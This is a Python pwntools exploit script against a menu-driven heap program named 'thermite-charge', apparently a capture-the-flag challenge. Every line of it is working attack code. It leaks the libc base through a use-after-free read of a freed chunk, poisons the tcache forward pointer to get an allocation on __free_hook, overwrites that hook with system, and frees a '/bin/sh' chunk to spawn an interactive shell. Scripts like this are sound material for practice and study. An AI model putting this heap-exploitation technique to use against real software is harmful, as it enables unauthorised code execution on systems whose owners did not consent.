#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./thermite-charge', checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
libc = ELF('./libc-2.31.so', checksec=False)


def start(gdbscript=None):
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    if args.GDB:
        return gdb.debug([elf.path], gdbscript=gdbscript or '', aslr=False)
    return process([elf.path])


def menu(p, choice):
    p.sendlineafter(b'> ', str(choice).encode())


def plant(p, slot, size, data):
    menu(p, 1)
    p.sendlineafter(b'): ', str(slot).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendafter(b'payload: ', data.ljust(size, b'\x00'))
    p.recvuntil(b'charge planted in slot')
    p.recvline()


def defuse(p, slot):
    menu(p, 2)
    p.sendlineafter(b'slot: ', str(slot).encode())
    p.recvline()


def rewire(p, slot, size, data):
    menu(p, 3)
    p.sendlineafter(b'slot: ', str(slot).encode())
    p.sendafter(b'new payload: ', data.ljust(size, b'\x00'))
    p.recvuntil(b'charge rewired')
    p.recvline()


def inspect(p, slot, size):
    menu(p, 4)
    p.sendlineafter(b'slot: ', str(slot).encode())
    p.recvuntil(b'payload: ')
    return p.recvn(size)


if __name__ == '__main__':
    p = start()

    plant(p, 0, 0x500, b'A')
    plant(p, 1, 0x20, b'B')
    defuse(p, 0)

    leak = u64(inspect(p, 0, 0x500)[:8])
    main_arena = libc.sym['__malloc_hook'] + 0x10
    libc.address = leak - (main_arena + 96)
    log.success('libc base:   %#x', libc.address)
    log.info('system:      %#x', libc.sym.system)
    log.info('__free_hook: %#x', libc.sym['__free_hook'])
    assert libc.address & 0xfff == 0, 'libc offset wrong'

    plant(p, 2, 0x20, b'C')
    plant(p, 3, 0x20, b'D')
    defuse(p, 2)
    defuse(p, 3)

    rewire(p, 3, 0x20, p64(libc.sym['__free_hook']))
    log.info('tcache fd overwritten -> __free_hook')

    plant(p, 4, 0x20, b'/bin/sh\x00')
    plant(p, 5, 0x20, p64(libc.sym.system))
    log.success('__free_hook = system')

    menu(p, 2)
    p.sendlineafter(b'slot: ', b'4')

    p.interactive()
